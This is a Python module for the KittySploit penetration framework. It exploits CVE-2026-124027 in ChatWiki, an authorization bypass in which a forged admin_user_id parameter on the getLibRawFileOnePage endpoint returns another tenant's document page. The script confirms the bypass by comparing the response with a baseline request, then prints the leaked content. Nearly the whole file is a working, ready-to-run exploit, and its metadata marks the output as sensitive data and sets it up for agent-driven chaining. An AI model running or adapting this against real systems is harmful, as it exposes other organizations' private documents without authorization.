#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-124027 — ChatWiki cross-tenant document page disclosure."""

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_DOC_ID = 2147483647


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "ChatWiki CVE-2026-124027 document page read",
        "description": (
            "Uses getLibRawFileOnePage with forged admin_user_id to read "
            "another tenant's document page."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-124027"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-124027"],
        "tags": ["chatwiki", "disclosure", "cve-2026-124027", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data", "file_read"],
            "chain": {
                "suggested_followups": ["scanner/http/chatwiki_cve_2026_124027_detect"],
            },
        },
    }

    def run(self):
        info = self.http_request(
            "GET",
            f"/manage/getLibFileInfo?id={_DOC_ID}",
            allow_redirects=False,
        )
        if not info or int(info.status_code or 0) != 401 or '"res":401' not in (info.text or ""):
            print_error("Expected 401 on getLibFileInfo")
            return False
        bypass = self.http_request(
            "GET",
            f"/manage/getLibRawFileOnePage?admin_user_id=1&id={_DOC_ID}&page=1",
            allow_redirects=False,
        )
        baseline = self.http_request(
            "GET",
            "/manage/getLibRawFileOnePage",
            allow_redirects=False,
        )
        if not bypass or not baseline:
            print_error("Page fetch failed")
            return False
        if int(bypass.status_code or 0) != 200 or int(baseline.status_code or 0) != 200:
            print_error("Non-200 on page endpoints")
            return False
        b2, b3 = bypass.text or "", baseline.text or ""
        if '"res":1' not in b2 or '"res":1' not in b3 or b2 == b3:
            print_error("Cross-tenant differential not observed")
            return False
        print_success("ChatWiki returned distinct document page content")
        print_status(b2[:800])
        self.set_info(severity="high", cve="CVE-2026-124027", document_id=_DOC_ID)
        return True